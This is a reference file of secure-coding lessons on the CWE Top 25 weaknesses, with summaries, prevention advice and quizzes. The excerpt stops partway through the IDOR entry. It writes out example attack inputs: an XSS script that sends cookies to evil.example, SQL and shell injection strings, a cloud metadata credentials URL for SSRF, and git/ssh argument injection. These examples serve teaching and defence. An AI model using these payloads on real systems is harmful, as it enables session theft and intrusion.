<!--
  CWE reference content. One "# CWE-<id>" section per weakness.
  Key/value lines directly under the heading are metadata.
  Sections: Summary, Impact, Prevention (bullets), Quiz.
  Quiz format:  "Q: question", then "- [ ] wrong" / "- [x] right", then "> explanation".
  Source of ranking data: https://cwe.mitre.org/top25/archive/2025/2025_cwe_top25.html
-->

# CWE-79
rank: 1
score: 60.38
kev: 7
lastYear: 1
name: Improper Neutralization of Input During Web Page Generation ('Cross-site Scripting')
short: Cross-site Scripting (XSS)
category: Injection
playground: xss

## Summary
The app puts user-controlled data into a page without encoding it for the spot where it lands (HTML text, an attribute, a `<script>` block, a URL). The browser can't tell your markup from the attacker's, so it runs both. Example: a search page echoes `?q=<script>new Image().src='//evil.example/?c='+document.cookie</script>`, and everyone who clicks that link sends their cookies to the attacker.

## Impact
The attacker's JavaScript runs in the victim's session: it can steal session tokens, act as the user, rewrite the page for phishing, or log keystrokes. In 2005 the Samy worm used stored XSS to spread to over a million MySpace profiles in about 20 hours. Its payload was a friend request and "samy is my hero". Real attackers are usually less sentimental.

## Prevention
- Use a templating engine that auto-escapes by default, and don't switch it off.
- Encode output for the exact context (HTML text, attribute, JS string, URL) — escaping for one context does not protect another.
- In browsers, prefer `textContent` / `setAttribute` over `innerHTML`; if you must render HTML, sanitize with a vetted library (e.g. DOMPurify).
- Add a strict Content-Security-Policy and `HttpOnly` cookies as defense in depth.

## Quiz
Q: Which is the most reliable primary defense against XSS?
- [ ] Blocking the word "script" in user input
- [x] Context-aware output encoding (ideally automatic via the template engine)
- [ ] Using HTTPS everywhere
- [ ] Validating input in the browser before the form is submitted
> Blocklists lose: `<img src=x onerror=alert(1)>` never says "script". HTTPS protects data in transit, not what the page does with it, and attackers skip client-side checks by sending requests directly. Encoding at output time, for the right context, neutralizes the data no matter where it came from.

Q: Data was HTML-escaped and then inserted inside a `<script>` block as a JS string. Is it safe?
- [ ] Yes, HTML escaping covers every context
- [x] No — JavaScript string context needs JavaScript encoding
- [ ] Yes, as long as the page uses a CSP
> Each context has its own special characters. Inside `<script>` the JavaScript parser is in charge: HTML entities aren't decoded, and an HTML escaper leaves backslashes and line breaks alone, though they can break out of a JS string. A CSP is a safety net, not a fix.

# CWE-89
rank: 2
score: 28.72
kev: 4
lastYear: 3
name: Improper Neutralization of Special Elements used in an SQL Command ('SQL Injection')
short: SQL Injection
category: Injection
playground: sqli

## Summary
User input is glued into an SQL string, so characters like `'` and `--` stop being data and start being SQL. Type `' OR '1'='1' --` as the user name in a login built this way and `WHERE name = '…' AND pw = '…'` becomes `WHERE name = '' OR '1'='1' --…`: always true, with the password check commented out.

## Impact
Reading or changing any data in the database, bypassing logins, and in some setups running commands on the database server. In 2023 the Cl0p gang used one SQL injection in the MOVEit Transfer file-sharing product (CVE-2023-34362) to steal data from over 2,000 organizations.

## Prevention
- Use parameterized queries / prepared statements for every value.
- Use an ORM's query builder correctly — raw-SQL escape hatches reintroduce the risk.
- Identifiers (table/column names, sort direction) can't be parameterized: map them through an allow-list.
- Run the application with a least-privilege database account.

## Quiz
Q: Why do prepared statements stop SQL injection?
- [ ] They escape quotes automatically
- [x] The query structure is sent separately from the values, so values can never become SQL syntax
- [ ] They check each value against the column's type
> It's not escaping: the database parses the statement with placeholders first, then binds the values as pure data. A value never passes through the SQL parser, so its quotes have nothing to break out of.

Q: A user picks a column to sort by (`?sort=price`). How do you make `ORDER BY` safe?
- [ ] Use a parameter placeholder for the column name
- [x] Check the value against a fixed allow-list of column names
- [ ] Remove spaces from the input
> Placeholders only work for values, not identifiers. Stripping spaces doesn't help either, because many databases accept comments like `/**/` in place of a space. An allow-list guarantees that only known column names reach the query.

# CWE-352
rank: 3
score: 13.64
kev: 0
lastYear: 4
name: Cross-Site Request Forgery (CSRF)
short: Cross-Site Request Forgery (CSRF)
category: Web & Requests

## Summary
The server trusts a state-changing request just because it arrived with the user's session cookie. The trouble is that browsers attach cookies to *every* request to your site, including requests started by someone else's page. So the attacker never needs your password: they only need you to visit their page while you're logged in. Example: `cat-pictures.example` contains a hidden `<form action="https://bank.example/transfer" method="post">` with `to=attacker&amount=5000`, plus one line of JavaScript that submits it on page load. Your browser dutifully sends the POST with your bank cookie, and the bank sees a perfectly normal transfer from you. Think of it as someone forging your signature by holding your hand while you sign.

## Impact
Anything the victim can do with one request, the attacker can make them do: change the account email (then use "forgot password" to take over the account), transfer money, add an admin, or change settings. The attacker can't read the response, but they rarely need to. In 2008, Princeton researchers Bill Zeller and Edward Felten found CSRF bugs on four major sites, including ING Direct, where a forged request could open a new account in the victim's name and move the victim's money into it. ING fixed it after the private report.

## Prevention
- Require an unpredictable anti-CSRF token (synchronizer or double-submit) on every state-changing request: another site can make the browser *send* a request but can't *read* your page to learn the token.
- Set session cookies with `SameSite=Lax` or `Strict` so browsers leave them off cross-site POSTs — a strong second layer, not a replacement for tokens.
- Never change state with `GET` requests: an `<img src>` or a link can trigger them, and `SameSite=Lax` still sends cookies on top-level GET navigations.
- Use your framework's built-in CSRF protection rather than rolling your own, and don't disable it to silence a 403.

## Quiz
Q: Why doesn't "the request carries a valid session cookie" prove the user meant to send it?
- [ ] Session cookies can expire in the middle of the request
- [ ] HTTPS can be intercepted, so the cookie may be stolen
- [x] Browsers attach cookies automatically, even when another site triggers the request
- [ ] The cookie might belong to a different browser tab
> Cookies are "ambient" credentials: the browser adds them to any request to your domain, whoever started it. Expiry and tabs are irrelevant, since the cookie is valid and shared across tabs. CSRF also doesn't need to steal the cookie; it borrows it. A CSRF token proves the request came from your own page.

Q: A developer adds a CSRF check to every POST handler but leaves `GET /account/delete?confirm=yes` as it is. What's the problem?
- [x] Any page can trigger it with `<img src="https://app.example/account/delete?confirm=yes">`
- [ ] Nothing: GET requests can't carry cookies
- [ ] Nothing: `SameSite=Lax` blocks all cross-site requests
> GET requests carry cookies, and an image tag fires one with no clicks needed. `SameSite=Lax` still sends cookies on top-level GET navigations, so a plain link works too. Rule: GET reads, other methods write, and the writes need a CSRF token.

Q: Forms start failing with 403 "invalid CSRF token" after a redesign. What's the right fix?
- [ ] Disable CSRF protection for those routes
- [ ] Accept the request if the token is missing but the cookie is valid
- [x] Make the new forms (or JavaScript calls) include the token the framework provides
> The 403 is the protection working: the new forms just aren't sending the token. Disabling it, or accepting requests without a token, reopens exactly the hole the check exists for. Only APIs that don't use cookies for auth (for example, a bearer token in a header) can safely skip CSRF tokens.

# CWE-862
rank: 4
score: 13.28
kev: 0
lastYear: 9
name: Missing Authorization
short: Missing Authorization
category: Access Control

## Summary
The application performs an action or returns data without checking whether the current user is allowed to. Often the check exists in the UI (a hidden button) but not on the server.

## Impact
Regular users reach admin functions, or anyone reads and modifies data that belongs to someone else.

## Prevention
- Enforce authorization on the server for every endpoint — hidden UI is not security.
- Deny by default: make routes require a role/policy unless explicitly marked public.
- Centralize checks (middleware, attributes/annotations, policies) so they can't be forgotten.
- Write tests that call privileged endpoints as low-privilege users.

## Quiz
Q: The "Delete user" button only shows for admins. Is the endpoint protected?
- [ ] Yes, regular users can't see the button
- [x] No — anyone can send the HTTP request directly
> Attackers talk to your API directly, not through your UI. Each request must be authorized on the server.

Q: What's the safest default for a new route?
- [x] Require authorization unless explicitly marked public
- [ ] Public unless explicitly protected
> Deny-by-default means a forgotten annotation fails closed instead of exposing the endpoint.

# CWE-787
rank: 5
score: 12.68
kev: 12
lastYear: 2
name: Out-of-bounds Write
short: Out-of-bounds Write
category: Memory Safety

## Summary
The program writes data past the end (or before the start) of a buffer. In memory-unsafe languages this silently corrupts neighbouring memory; memory-safe languages catch it at runtime.

## Impact
Corrupted data, crashes, and — very often — arbitrary code execution, because attackers can overwrite return addresses, function pointers or object metadata.

## Prevention
- Validate every index and length against the real buffer size before writing.
- Prefer containers and views that carry their size (`std::vector`, `std::array`, `std::string`, `std::span`) and use checked access such as `.at()` — plain `operator[]` is not bounds-checked, even on these types. Prefer memory-safe languages where you can.
- Compile with hardening: stack protector, `_FORTIFY_SOURCE`, ASan in testing, and fuzz your parsers.
- In managed languages, avoid `unsafe`/native code paths unless necessary — that's where this bug comes back.

## Quiz
Q: In Java, writing `arr[10]` on a 10-element array...
- [ ] Silently corrupts memory
- [x] Throws ArrayIndexOutOfBoundsException
- [ ] Is a compile error
> Managed runtimes check bounds. The bug becomes a crash (denial of service) instead of memory corruption — unless you use unsafe/native code.

Q: Why is an out-of-bounds write in C so dangerous?
- [ ] It always crashes immediately
- [x] It can overwrite control data like return addresses, enabling code execution
- [ ] It only affects performance
> Nothing stops the write, so attackers can shape adjacent memory to hijack control flow.

# CWE-22
rank: 6
score: 8.99
kev: 10
lastYear: 5
name: Improper Limitation of a Pathname to a Restricted Directory ('Path Traversal')
short: Path Traversal
category: Files & Data
playground: path

## Summary
A file path is built from user input, and sequences like `../` or absolute paths let the user escape the intended directory.

## Impact
Reading secrets (config files, keys, `/etc/passwd`), overwriting files, or achieving code execution by writing into executable locations.

## Prevention
- Prefer indirect references: map an ID to a filename on the server instead of accepting paths.
- If you must accept a name, canonicalize (resolve) the full path and verify it is still inside the base directory.
- Reject absolute paths and path separators when only a simple file name is expected.
- Run with least privilege so the process can't read sensitive files anyway.

## Quiz
Q: Why is removing "../" from the input not enough?
- [ ] It is enough
- [x] Inputs like "....//" become "../" after one pass, and absolute paths or encodings bypass it
> Filtering is fragile. Resolve the final path and check it's inside the allowed directory.

Q: What's the robust check?
- [x] Resolve the full canonical path, then verify it starts with the canonical base directory
- [ ] Check that the name ends with ".txt"
- [ ] URL-decode the input once
> Canonicalization removes `..`, symlinks and redundant separators, so the containment check sees the real target.

# CWE-416
rank: 7
score: 8.47
kev: 14
lastYear: 8
name: Use After Free
short: Use After Free
category: Memory Safety

## Summary
Memory is used after it has been freed. The allocator may have handed that memory to something else, so the stale pointer now reads or writes another object.

## Impact
Crashes and frequently arbitrary code execution — attackers groom the heap so the freed slot is refilled with data they control (e.g. a fake vtable).

## Prevention
- Use RAII and smart pointers (`std::unique_ptr`, `std::shared_ptr`) instead of manual `delete`/`free`.
- Keep a single clear owner for each allocation. Setting a pointer to `NULL` after freeing helps, but only for that one variable — any other copies of the pointer still dangle.
- Beware of iterators/references into containers that may reallocate.
- Test with AddressSanitizer and fuzzing; in managed code, watch out for disposed objects and native handles.

## Quiz
Q: Which C++ tool most directly prevents use-after-free from manual ownership mistakes?
- [x] std::unique_ptr / RAII ownership
- [ ] Using `int` instead of `size_t`
- [ ] Adding more comments
> RAII ties the lifetime of memory to an owner object, removing manual `delete` calls and the dangling pointers they leave.

Q: In a garbage-collected language, what's the closest equivalent bug?
- [ ] There is none at all
- [x] Using an object after it was disposed/closed (e.g. a closed stream or native handle)
> GC prevents raw use-after-free, but resources with explicit lifetimes (handles, buffers from pools, native memory) can still be used after release.

# CWE-125
rank: 8
score: 7.88
kev: 3
lastYear: 6
name: Out-of-bounds Read
short: Out-of-bounds Read
category: Memory Safety

## Summary
The program reads past the boundaries of a buffer, typically because a length or index comes from untrusted input and isn't validated.

## Impact
Leaking secrets from adjacent memory (Heartbleed is the classic example), bypassing ASLR, or crashing.

## Prevention
- Never trust lengths from the network or files — check them against the actual data size.
- Use bounds-checked accessors and slices/spans that carry their length.
- Avoid sending out buffers from APIs that return uninitialized memory (e.g. `Buffer.allocUnsafe`) — strictly a related bug (CWE-908, use of uninitialized resource), but it leaks old memory the same way.
- Fuzz parsers and run tests under AddressSanitizer.

## Quiz
Q: A packet says "my payload is 64 KB" but only 1 byte arrives. The server echoes back 64 KB. What happened?
- [x] An out-of-bounds read leaked adjacent memory
- [ ] A buffer overflow wrote past the buffer
- [ ] Nothing — this is fine
> That's Heartbleed: the attacker-supplied length was trusted, so the server read and returned memory beyond the real payload.

Q: Which check prevents it?
- [ ] Check the claimed length is positive
- [x] Check the claimed length is ≤ the number of bytes actually received
> The claimed length must be validated against the real buffer size.

# CWE-78
rank: 9
score: 7.85
kev: 20
lastYear: 7
name: Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection')
short: OS Command Injection
category: Injection
playground: cmd

## Summary
User input ends up in a command line that a shell runs, so `;`, `&&`, `|` or `$( )` start extra commands. A "ping a host" feature that runs `ping -c 1 <host>` will happily run `ping -c 1 8.8.8.8; cat /etc/passwd` if the "host" asks it to.

## Impact
The attacker runs any command on the server, with the app's privileges. By KEV count, this is the most actively exploited weakness on the 2025 list. In 2024 attackers used a command injection in Palo Alto's GlobalProtect VPN (CVE-2024-3400) to get root on the very firewalls that were supposed to keep them out.

## Prevention
- Avoid the shell: use a library API instead of calling an external program when possible.
- If you must run a program, pass arguments as an array (argv) with no shell, and use `--` before user values.
- Validate input against a strict allow-list (e.g. a hostname regex).
- Never build command strings with concatenation or interpolation.

## Quiz
Q: Which is safe?
- [ ] `os.system("ping -c 1 " + host)`
- [x] `subprocess.run(["ping", "-c", "1", "--", host])`
- [ ] `subprocess.run("ping -c 1 " + host, shell=True)`
> Both wrong options pass a single string to a shell, and the shell interprets `;`. With an argument array and no shell, `;` and `&&` are just characters inside one argument.

Q: Even with an argv array, what can still go wrong?
- [x] A value beginning with `-` may be read as an option (argument injection)
- [ ] The shell can still interpret `;` inside the value
> No shell is involved, but the program still parses its own arguments. For `ssh`, a "hostname" like `-oProxyCommand=...` is an option that runs a command. That's why validation and the `--` end-of-options marker still matter.

# CWE-94
rank: 10
score: 7.57
kev: 7
lastYear: 11
name: Improper Control of Generation of Code ('Code Injection')
short: Code Injection
category: Injection

## Summary
The app builds code from user input and runs it through `eval`, dynamic compilation, expression or template engines, or scripting hosts. SQL injection lets attackers write database queries. Code injection lets them write part of your application.

## Impact
The attacker can run any code inside the application process and reach everything it can. The 2017 Equifax breach (about 147 million people) started with an Apache Struts bug (CVE-2017-5638): Struts evaluated an OGNL expression that attackers hid in the HTTP `Content-Type` header.

## Prevention
- Never pass user input to `eval`, `exec`, `Function`, script engines or runtime compilers.
- Parse data with data parsers (`JSON.parse`, `ast.literal_eval`) or write a small domain-specific parser.
- If you need user formulas, use a sandboxed, purpose-built expression library with a restricted grammar.
- Don't let users control template source code (server-side template injection).

## Quiz
Q: A calculator endpoint runs `eval(expression)`. What's the right fix?
- [ ] Block the word "import"
- [x] Parse the expression with a restricted grammar that only allows numbers and operators
- [ ] Wrap eval in try/catch
> Blocklists lose: attackers rebuild forbidden words at runtime (`'__imp' + 'ort__'`) or reach dangerous classes through `().__class__`. A try/catch only hides the errors. A dedicated parser can only ever produce arithmetic.

Q: What's a safe way to turn the string `"[1, 2, 3]"` into a list in Python?
- [ ] eval()
- [ ] eval() with `__builtins__` set to an empty dict
- [x] json.loads() or ast.literal_eval()
> An empty `__builtins__` is a well-known "sandbox" that is just as well known to be bypassed. `json.loads` and `ast.literal_eval` only parse literals and can't call anything.

# CWE-120
rank: 11
score: 6.96
kev: 0
lastYear: N/A
name: Buffer Copy without Checking Size of Input ('Classic Buffer Overflow')
short: Classic Buffer Overflow
category: Memory Safety

## Summary
Data is copied into a fixed-size buffer without checking that it fits — the textbook `strcpy(buf, input)` bug.

## Impact
Memory corruption leading to crashes or code execution.

## Prevention
- Never use unbounded copy functions (`strcpy`, `strcat`, `gets`, `sprintf`).
- Use size-aware functions (`snprintf`, `strncpy` + explicit termination, `memcpy` with checked length) or `std::string`.
- Check the input length before copying and reject what doesn't fit.
- Enable compiler hardening and static analysis that flags banned functions.

## Quiz
Q: Which function is inherently unsafe and should never be used?
- [x] gets()
- [ ] fgets()
- [ ] snprintf()
> `gets` has no way to know the buffer size; it was removed from C11.

Q: What does a classic buffer overflow have in common with CWE-787?
- [x] It's a specific way to cause an out-of-bounds write
- [ ] Nothing, they are unrelated
> CWE-120 is a child of the broader out-of-bounds write weakness: the overflow happens during a copy.

# CWE-434
rank: 12
score: 6.87
kev: 4
lastYear: 10
name: Unrestricted Upload of File with Dangerous Type
short: Unrestricted File Upload
category: Files & Data

## Summary
Users can upload files of any type to a location where they're executed or served — e.g. a `.php` or `.jsp` file dropped into the web root.

## Impact
Remote code execution (web shells), stored XSS via HTML/SVG uploads, or malware distribution.

## Prevention
- Allow-list extensions *and* verify content (magic bytes); never trust the client's Content-Type.
- Generate your own random file names; never use the uploaded name for storage.
- Store uploads outside the web root (or in object storage) and serve them with `Content-Disposition: attachment` and a safe Content-Type.
- Enforce size limits.

## Quiz
Q: The server checks `Content-Type: image/png`. Is that enough?
- [ ] Yes
- [x] No — that header is chosen by the client and trivially forged
> Validate the extension against an allow-list and inspect the content; store with a server-generated name.

Q: Why store uploads outside the web root?
- [x] So the web server never executes or directly serves them as code
- [ ] To save disk space
> Even if a dangerous file slips through, it can't be requested and run.

# CWE-476
rank: 13
score: 6.41
kev: 0
lastYear: 21
name: NULL Pointer Dereference
short: NULL Pointer Dereference
category: Memory Safety

## Summary
The program uses a pointer or reference that is null — often a lookup or allocation result that wasn't checked.

## Impact
Crashes (denial of service). In C/C++ kernels or with mapped low memory it can occasionally be escalated further.

## Prevention
- Check return values of allocations and lookups before use.
- Use types that express absence: `Optional`, nullable reference types (C#), `std::optional`, type checkers (mypy/TypeScript strict).
- Fail gracefully with a clear error instead of crashing the process.

## Quiz
Q: In C#, what feature helps catch null dereferences at compile time?
- [x] Nullable reference types (`#nullable enable`)
- [ ] The `dynamic` keyword
- [ ] `unsafe` blocks
> With nullable reference types, the compiler warns when you dereference something that might be null.

Q: Why is a NULL dereference a *security* issue in a web service?
- [x] An attacker who can trigger it repeatedly can crash the service (denial of service)
- [ ] It isn't
> Availability is part of security. Unhandled exceptions or segfaults from attacker input are DoS vectors.

# CWE-121
rank: 14
score: 5.75
kev: 4
lastYear: N/A
name: Stack-based Buffer Overflow
short: Stack-based Buffer Overflow
category: Memory Safety

## Summary
A buffer on the stack (a local array) is overflowed. Because return addresses live on the stack, this is the classic route to hijacking control flow.

## Impact
Code execution by overwriting the saved return address or other stack data; crashes.

## Prevention
- Bounds-check all writes into local arrays; prefer `std::array::at`, `std::string`, `std::vector`.
- Avoid `alloca` and variable-length arrays with attacker-controlled sizes.
- Compile with stack canaries (`-fstack-protector-strong`), `_FORTIFY_SOURCE`, and keep ASLR/NX enabled.

## Quiz
Q: What does a stack canary do?
- [x] Detects overwritten stack data before the function returns and aborts
- [ ] Prevents all buffer overflows
- [ ] Encrypts the stack
> A canary is a secret value next to the return address. If an overflow changes it, the program aborts instead of returning into attacker data. It mitigates, but doesn't fix, the bug.

Q: In managed languages, what's the stack-overflow risk instead?
- [x] Unbounded recursion causing a StackOverflowError/crash (DoS)
- [ ] Return address overwrite
> Bounds checks prevent stack smashing, but attacker-controlled recursion depth (e.g. deeply nested JSON) can still exhaust the stack.

# CWE-502
rank: 15
score: 5.23
kev: 11
lastYear: 16
name: Deserialization of Untrusted Data
short: Insecure Deserialization
category: Files & Data

## Summary
The application deserializes attacker-controlled data with a format that can instantiate arbitrary types (pickle, Java serialization, BinaryFormatter, YAML with tags). Object construction and "magic" methods run attacker-chosen code paths ("gadget chains").

## Impact
Remote code execution, often pre-authentication.

## Prevention
- Don't deserialize untrusted data with native object serializers — use data-only formats like JSON into explicit DTOs.
- If a polymorphic serializer is required, use strict type allow-lists.
- Sign (HMAC) serialized data you round-trip through clients, and verify before parsing.
- Use safe loaders (`yaml.safe_load`, Jackson without default typing).

## Quiz
Q: Which Python call is dangerous on untrusted input?
- [x] pickle.loads(data)
- [ ] json.loads(data)
> Pickle can invoke arbitrary callables during loading (`__reduce__`). JSON only produces plain data.

Q: Why can merely *loading* an object lead to code execution?
- [x] Deserializers call constructors/magic methods that attackers can chain together (gadgets)
- [ ] They can't — code only runs when you call methods afterwards
> Gadget chains abuse code that runs automatically during deserialization.

# CWE-122
rank: 16
score: 5.21
kev: 6
lastYear: N/A
name: Heap-based Buffer Overflow
short: Heap-based Buffer Overflow
category: Memory Safety

## Summary
A buffer allocated on the heap (`malloc`/`new`) is overflowed, frequently because the allocation size was computed wrongly (integer overflow, off-by-one, missing terminator).

## Impact
Heap metadata or neighbouring objects are corrupted, often leading to code execution.

## Prevention
- Compute sizes with overflow checks (`calloc`, `__builtin_mul_overflow`, or size limits).
- Remember the `+1` for string terminators — or use `std::string`/`std::vector`.
- Validate lengths before copying into allocated buffers.
- Fuzz and test with AddressSanitizer.

## Quiz
Q: `malloc(count * sizeof(item))` — what can go wrong if `count` is attacker-controlled?
- [x] The multiplication overflows, allocating a tiny buffer that's then overflowed
- [ ] Nothing, malloc checks it
> Integer overflow in size calculations is a classic root cause of heap overflows. Use `calloc` or check before multiplying.

Q: `char *p = malloc(strlen(s)); strcpy(p, s);` — what's wrong?
- [x] No room for the NUL terminator: one-byte heap overflow
- [ ] Nothing
> `strlen` doesn't count the terminator. Off-by-one heap overflows are exploitable.

# CWE-863
rank: 17
score: 4.14
kev: 4
lastYear: 18
name: Incorrect Authorization
short: Incorrect Authorization
category: Access Control

## Summary
An authorization check exists but is wrong: it checks the wrong thing, trusts client-supplied data (like a role in a cookie or request body), or uses flawed logic.

## Impact
Privilege escalation and unauthorized access, often harder to spot than a missing check because the code "looks" protected.

## Prevention
- Base decisions on server-side session/identity data, never on client-supplied roles or flags.
- Check permission for the specific action *and* resource.
- Use well-tested policy frameworks; keep rules simple and centralized.
- Test the negative paths: every role × every action.

## Quiz
Q: The request body includes `"isAdmin": true` and the server uses it to authorize. Problem?
- [x] Yes — the client controls it
- [ ] No, it's in the body not the URL
> Anything the client sends can be modified. Roles must come from the server-side session or token claims you verify.

Q: What's the difference between CWE-862 and CWE-863?
- [x] 862: no check at all; 863: a check exists but is wrong
- [ ] They're identical
> Both lead to the same outcome, but 863 is about flawed logic in an existing check.

# CWE-20
rank: 18
score: 4.09
kev: 2
lastYear: 12
name: Improper Input Validation
short: Improper Input Validation
category: Files & Data

## Summary
Input isn't checked for the properties the code relies on — type, range, length, format, or business rules (e.g. negative quantities).

## Impact
Varies widely: logic abuse (free products, negative transfers), crashes, and it's often the root cause enabling other weaknesses.

## Prevention
- Validate on the server, at trust boundaries, using allow-lists (what is *allowed*), not blocklists.
- Check type, range, length and format; parse into strong types early.
- Enforce business rules (quantity > 0, amount ≤ balance) server-side.
- Use schema validation libraries (pydantic, Joi/zod, Bean Validation, DataAnnotations).

## Quiz
Q: A shop computes `total = price * quantity`. What input breaks it?
- [x] A negative quantity, giving a negative total (credit)
- [ ] A very small price
> Business-logic constraints are part of validation: quantity must be a positive integer within limits.

Q: Client-side validation in JavaScript is...
- [ ] Sufficient on its own
- [x] Good for UX, but must be repeated on the server
> Attackers bypass the browser entirely. Server-side validation is the security control.

# CWE-284
rank: 19
score: 4.07
kev: 1
lastYear: N/A
name: Improper Access Control
short: Improper Access Control
category: Access Control

## Summary
The umbrella weakness for failing to restrict who can access a resource. Typical examples: debug/admin interfaces exposed, files or resources with overly broad permissions, or access decided by something an attacker can control (like the source IP header).

## Impact
Unauthorized read/write access to data or functionality.

## Prevention
- Inventory every entry point (including debug, health, management endpoints) and protect or disable them in production.
- Never base access control on spoofable values like `X-Forwarded-For`, Referer, or hidden fields.
- Apply least privilege to files, processes and service accounts.
- Deny by default.

## Quiz
Q: An admin API is "restricted" to requests whose `X-Forwarded-For` header is 127.0.0.1. Safe?
- [ ] Yes
- [x] No — clients can set that header themselves
> Headers are attacker-controlled unless set by a trusted proxy that strips client values. Use real authentication.

Q: Which file permission is appropriate for a private key file?
- [x] Readable only by the owning service account (e.g. 0600)
- [ ] World-readable (0644)
> Least privilege applies to the filesystem too.

# CWE-200
rank: 20
score: 4.01
kev: 1
lastYear: 17
name: Exposure of Sensitive Information to an Unauthorized Actor
short: Sensitive Information Exposure
category: Info & Resources

## Summary
The application reveals information that should be private: stack traces, internal paths, secrets, other users' data, or more fields than the client needs.

## Impact
Leaks help attackers plan further attacks or directly expose personal data, credentials and tokens.

## Prevention
- Return generic error messages to clients; log details server-side.
- Use explicit response DTOs/serializers that whitelist fields — never serialize whole database entities.
- Disable debug mode and verbose errors in production.
- Don't log secrets or tokens.

## Quiz
Q: An API returns the full `User` object including `passwordHash`. Fix?
- [x] Map to a response DTO containing only the fields the client needs
- [ ] Hide the field in the frontend
> If it's in the response, the attacker has it. Choose fields explicitly on the server.

Q: Showing a stack trace on a 500 error page is...
- [ ] Helpful and harmless
- [x] An information leak — reveals framework versions, paths and code structure
> Show a generic message plus a correlation ID; keep details in logs.

# CWE-306
rank: 21
score: 3.47
kev: 11
lastYear: 25
name: Missing Authentication for Critical Function
short: Missing Authentication
category: Access Control

## Summary
A critical function (admin action, configuration change, data export, device control) can be invoked without proving identity at all.

## Impact
Anyone who can reach the endpoint can perform the action — frequently exploited in appliances and management interfaces.

## Prevention
- Require authentication on every non-public endpoint; deny by default via global middleware/filters.
- Don't rely on "nobody knows this URL" or network location alone.
- Re-authenticate for highly sensitive actions.

## Quiz
Q: An undocumented `/internal/reset-config` endpoint has no login. "Nobody knows the URL." Safe?
- [ ] Yes, obscurity is enough
- [x] No — URLs leak via JS bundles, logs, scanners and brute force
> Security through obscurity is not authentication.

Q: Best way to avoid forgetting authentication on a new endpoint?
- [x] Global authentication requirement with explicit opt-out for public routes
- [ ] Code review only
> Fail-closed defaults make the safe behavior automatic.

# CWE-918
rank: 22
score: 3.36
kev: 0
lastYear: 19
name: Server-Side Request Forgery (SSRF)
short: Server-Side Request Forgery (SSRF)
category: Web & Requests
playground: ssrf

## Summary
The server fetches a URL the user supplied, for example for a link preview, a webhook or "import from URL". That makes the server a proxy that runs *inside* your network. The attacker can't reach `http://localhost:8080/admin` or `http://10.0.0.5:6379/` from the internet, but your server can, and it will happily fetch them if asked nicely. Example: the attacker submits `http://169.254.169.254/latest/meta-data/iam/security-credentials/` as their "profile picture URL", and the server fetches the cloud provider's metadata service and hands back temporary cloud credentials.

## Impact
Reading internal admin panels and databases, stealing cloud credentials from the metadata service, and scanning the internal network from the inside. Public analyses of the 2019 Capital One breach describe this pattern: a misconfigured web application firewall on AWS was tricked into requesting the metadata service, and the credentials it returned were used to download data on more than 100 million people. AWS later introduced IMDSv2, which requires a session token that a simple forwarded GET request can't obtain.

## Prevention
- Allow-list the hosts and schemes the feature actually needs; for "fetch any URL" features, allow only `http` and `https`.
- Resolve the hostname and reject private, loopback, link-local and metadata addresses, then connect to the exact IP you checked — otherwise DNS rebinding lets a name resolve to a public IP for the check and to `127.0.0.1` for the fetch.
- Disable redirects or re-validate every hop: a public URL can answer with a redirect to `http://169.254.169.254/`.
- Segment the network so the fetching service can't reach anything sensitive, and require IMDSv2 on AWS.

## Quiz
Q: A URL-preview feature rejects any URL whose host is `localhost` or `127.0.0.1`. Why isn't that enough?
- [ ] It is enough: other addresses aren't reachable from the server
- [ ] It is enough, as long as the check is case-insensitive
- [ ] Attackers can only get around it if the server runs in the cloud
- [x] The same target can be reached as `127.0.0.2`, `[::1]`, `2130706433`, an attacker's DNS name, or via a redirect
> A blocklist of strings loses to the many spellings of the same address: all of `127.0.0.0/8`, IPv6 loopback, decimal IPs, DNS names that resolve to internal IPs, and redirects. Internal networks exist outside the cloud too. Check the *resolved* IP against blocked ranges, or better, use an allow-list.

Q: What's the classic high-value SSRF target in cloud environments?
- [ ] The application's own public homepage
- [x] The instance metadata service at `169.254.169.254`, which can return credentials
- [ ] The cloud provider's public status page
> Fetching your own public pages gains the attacker nothing they couldn't get directly. The metadata service is only reachable from inside the instance and can hand out the instance's credentials, which may give access to storage buckets or the whole cloud account.

Q: The server resolves the hostname, checks the IP is public, then calls `fetch(url)`. How can an attacker still reach an internal service?
- [x] DNS rebinding: their domain returns a public IP for the check and `127.0.0.1` when `fetch` resolves it again
- [ ] By adding a port number to the URL
- [ ] By using `https` instead of `http`
> Checking and connecting are two separate DNS lookups, and the attacker controls the DNS answers, so they can change in between (with a very short TTL). Ports and schemes don't change which IP is contacted. The fix is to connect to the IP you validated, for example in the HTTP client's connect hook, or to route through an egress proxy that enforces the policy.

# CWE-77
rank: 23
score: 3.15
kev: 2
lastYear: 13
name: Improper Neutralization of Special Elements used in a Command ('Command Injection')
short: Command Injection
category: Injection

## Summary
The general form of command injection: input changes the meaning of a command sent to *any* interpreter, not just the OS shell. That includes a `git` or `ffmpeg` argument list, an SMTP conversation, and LDAP or Redis commands. The most common modern form is *argument injection*: you avoided the shell, but input that starts with `-` is read as an option.

## Impact
Depends on the interpreter: reading or writing files, tampering with data, or running code (e.g. `git` options like `--upload-pack`). In 2024, PHP-CGI on Windows (CVE-2024-4577) let attackers pass options to PHP by sending a soft hyphen that Windows converted into a real `-`. It reopened a 12-year-old bug (CVE-2012-1823) whose fix blocked `-` but not its lookalike.

## Prevention
- Pass data as separate, typed arguments — never by building a command string.
- Validate input against a strict allow-list format, and reject leading `-`.
- Use `--` to mark the end of options before user-provided values.
- Prefer native libraries over invoking external tools.

## Quiz
Q: `subprocess.run(["git", "clone", repo_url])` with `repo_url = "--upload-pack=touch /tmp/pwned"`. Vulnerable?
- [x] Yes — argument injection: the value is parsed as an option
- [ ] No — no shell is involved
> Avoiding the shell stops shell metacharacters, but `git` still parses its own options and will run whatever "upload-pack" program you name. Validate the URL and put `--` before it.

Q: How does CWE-77 relate to CWE-78?
- [x] CWE-78 (OS command injection) is a specific kind of CWE-77
- [ ] CWE-77 is a specific kind of CWE-78
- [ ] They're unrelated
> CWE-77 covers injection into any command interpreter. CWE-78 is the special case where that interpreter is the OS shell.

# CWE-639
rank: 24
score: 2.62
kev: 0
lastYear: 30
name: Authorization Bypass Through User-Controlled Key
short: IDOR (User-Controlled Key)
category: Access Control

## Summary
Also known as IDOR (Insecure Direct Object Reference): the user supplies an ID (`/invoices/1043`) and the server returns that record without checking it belongs to them.

## Impact
Horizontal privilege escalation — reading or modifying other users' records simply by changing a number.

## Prevention
- Scope every query by the current user/tenant (`WHERE id = ? AND owner_id = ?`).
